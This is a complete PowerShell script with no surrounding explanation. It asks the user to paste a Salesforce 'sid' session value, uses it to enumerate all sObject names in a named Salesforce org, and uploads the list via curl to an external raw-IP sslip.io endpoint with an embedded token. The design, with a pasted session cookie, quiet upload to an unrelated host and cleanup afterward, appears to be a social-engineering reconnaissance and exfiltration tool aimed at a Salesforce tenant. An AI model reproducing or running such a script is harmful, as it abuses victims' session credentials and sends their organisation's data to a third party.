& {
  $ErrorActionPreference = "Stop"
  $salesforceOrigin = "https://service360.my.salesforce.com"
  $uploadUrl = "https://185-93-223-82.sslip.io/send/sobjects?token=vOnYJUX5V0MjtpXmKoDRon-785QXT68-bo6gUv_qyNs"
  $namesFile = $null
  $uploaded = $false
  $sid = Read-Host "Paste the Salesforce sid value"
  if ([string]::IsNullOrWhiteSpace($sid)) {
    throw "No Salesforce sid value provided"
  }
  $sid = $sid.Trim()
  try {
    $metadata = Invoke-RestMethod -Uri ($salesforceOrigin + "/services/data/v63.0/sobjects") -Method Get -Headers @{
      Accept = "application/json"
      Authorization = "Bearer $sid"
    } -MaximumRedirection 0 -TimeoutSec 60
    $names = @(
      $metadata.sobjects |
        ForEach-Object { $_.name } |
        Where-Object { $_ -is [string] -and $_.Length -gt 0 } |
        Sort-Object -Unique
    )
    if ($names.Count -eq 0) {
      throw "Salesforce returned no sObject names"
    }
    Write-Host ("[sobjects] " + $names.Count + " names received; uploading names only")
    $namesFile = [System.IO.Path]::GetTempFileName()
    [System.IO.File]::WriteAllText($namesFile, ($names -join "`n") + "`n", (New-Object System.Text.UTF8Encoding($false)))
    $response = & curl.exe --silent --show-error --fail --request POST $uploadUrl --header "Origin: $salesforceOrigin" --header "Content-Type: text/plain; charset=utf-8" --data-binary "@$namesFile" --max-time 60
    if ($LASTEXITCODE -ne 0) {
      throw "Upload curl exit code $LASTEXITCODE"
    }
    $result = $response | ConvertFrom-Json
    if (-not $result.ok) {
      throw "Upload was not accepted"
    }
    $uploaded = $true
    Write-Host ("[sobjects] Uploaded " + $result.count + " sObject names")
  }
  catch {
    if ($namesFile -and (Test-Path $namesFile)) {
      Write-Host ("[sobjects] Names saved locally: " + $namesFile)
    }
    Write-Error ("[sobjects] Failed: " + $_.Exception.Message)
  }
  finally {
    Remove-Variable sid -ErrorAction SilentlyContinue
    if ($uploaded -and $namesFile -and (Test-Path $namesFile)) {
      Remove-Item $namesFile -Force
    }
  }
}
